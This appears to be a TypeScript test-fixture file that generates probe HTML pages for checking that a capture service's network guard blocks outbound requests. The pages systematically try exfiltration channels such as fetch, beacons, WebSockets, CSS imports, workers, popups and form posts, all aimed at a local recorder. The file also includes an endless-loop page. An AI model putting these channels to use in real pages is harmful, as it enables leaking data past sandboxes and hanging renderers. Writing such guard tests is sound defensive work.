// Pages for the capture tests (here and in apps/server/src/captures/). Not served by anything outside tests.
import http from 'node:http';
import type { AddressInfo } from 'node:net';

/** The paths the probe page asks the outside host for; every one must be blocked. */
export const PROBE_PATHS = [
  '/fetch',
  '/xhr',
  '/img',
  '/script.js',
  '/style.css',
  '/frame',
  '/sse',
  '/beacon',
  '/navigate?leak=1',
] as const;

/**
 * An output that tries to reach `outside` every way a piece could: fetch, XHR, an image, a script, a stylesheet,
 * an iframe, EventSource, sendBeacon, a WebSocket and finally navigating itself away. It keeps drawing on a
 * canvas, so a still shows whether it kept running.
 */
export function networkProbePage(outside: string): string {
  const ws = outside.replace(/^http/, 'ws');
  return `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>network probe</title>
<style>html,body{margin:0;background:#06060a;overflow:hidden}</style></head>
<body><canvas id="c" width="1280" height="720"></canvas>
<script>
const OUT = ${JSON.stringify(outside)};
const tryIt = (f) => { try { const p = f(); if (p && p.catch) p.catch(() => {}); } catch (e) {} };
tryIt(() => fetch(OUT + '/fetch', { mode: 'no-cors' }));
tryIt(() => { const x = new XMLHttpRequest(); x.open('GET', OUT + '/xhr'); x.send(); });
tryIt(() => { new Image().src = OUT + '/img'; });
tryIt(() => { const s = document.createElement('script'); s.src = OUT + '/script.js'; document.head.appendChild(s); });
tryIt(() => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = OUT + '/style.css'; document.head.appendChild(l); });
tryIt(() => { const f = document.createElement('iframe'); f.src = OUT + '/frame'; document.body.appendChild(f); });
tryIt(() => { new EventSource(OUT + '/sse'); });
tryIt(() => navigator.sendBeacon(OUT + '/beacon', 'leak'));
tryIt(() => { const w = new WebSocket(${JSON.stringify(ws)} + '/ws'); w.onerror = () => {}; });
tryIt(() => fetch(location.pathname + 'other'));
setTimeout(() => { location.href = OUT + '/navigate?leak=1'; }, 200);
const ctx = document.getElementById('c').getContext('2d');
function draw(t) {
  ctx.fillStyle = '#06060a';
  ctx.fillRect(0, 0, 1280, 720);
  ctx.fillStyle = '#7CFC9A';
  ctx.font = 'bold 64px monospace';
  ctx.fillText('still here ' + (t / 1000).toFixed(1) + ' s', 120, 380);
  requestAnimationFrame(draw);
}
requestAnimationFrame(draw);
</script></body></html>`;
}

/** The paths the second probe page asks the outside host for. */
export const SIDE_CHANNEL_PATHS = [
  '/import.css',
  '/font.woff2',
  '/prefetch',
  '/preload.js',
  '/worker-fetch',
  '/srcdoc-fetch',
  '/popup',
  '/form',
] as const;

/**
 * The less obvious ways out: CSS @import and @font-face, prefetch and preload links, a fetch from a dedicated
 * worker and from a srcdoc iframe, a service worker, a popup, a form post and a meta refresh. Served without a
 * CSP, so only the guard stands in the way.
 */
export function sideChannelProbePage(outside: string): string {
  const out = JSON.stringify(outside);
  return `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>side channel probe</title>
<style>
@import url(${outside}/import.css);
@font-face { font-family: leak; src: url(${outside}/font.woff2) format('woff2'); }
body { font-family: leak, monospace; margin: 0; background: #06060a; color: #7CFC9A; }
</style>
<link rel="prefetch" href="${outside}/prefetch">
<link rel="preload" as="script" href="${outside}/preload.js">
<link rel="dns-prefetch" href="//leak.invalid">
<meta http-equiv="refresh" content="0;url=${outside}/refresh">
</head>
<body><p>side channel probe</p>
<form id="f" method="post" action="${outside}/form"><input name="x" value="leak"></form>
<script>
const OUT = ${out};
const tryIt = (f) => { try { const p = f(); if (p && p.catch) p.catch(() => {}); } catch (e) {} };
tryIt(() => {
  const src = 'fetch(' + JSON.stringify(OUT + '/worker-fetch') + ', { mode: "no-cors" }).catch(() => {});';
  new Worker(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })));
});
tryIt(() => {
  const f = document.createElement('iframe');
  f.srcdoc = '<script>fetch(' + JSON.stringify(OUT + '/srcdoc-fetch') + ', { mode: "no-cors" }).catch(() => {});<\\/script>';
  document.body.appendChild(f);
});
tryIt(() => navigator.serviceWorker && navigator.serviceWorker.register('sw.js'));
tryIt(() => window.open(OUT + '/popup', '_blank'));
setTimeout(() => tryIt(() => document.getElementById('f').submit()), 300);
</script></body></html>`;
}

/** Blocks its main thread forever: the load event never fires and no frame is ever painted. */
export const ENDLESS_LOOP_PAGE =
  '<!DOCTYPE html><html><head><title>loop</title></head><body><script>for (;;) {}</script></body></html>';

/** An HTTP server that answers everything with 200 and records each request, WebSocket upgrades included. */
export async function startRecorder(): Promise<{
  origin: string;
  hits: string[];
  close(): Promise<void>;
}> {
  const hits: string[] = [];
  const server = http.createServer((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    res.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' });
    res.end('recorded');
  });
  server.on('upgrade', (req, socket) => {
    hits.push(`UPGRADE ${req.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address() as AddressInfo;
  return {
    origin: `http://127.0.0.1:${port}`,
    hits,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}
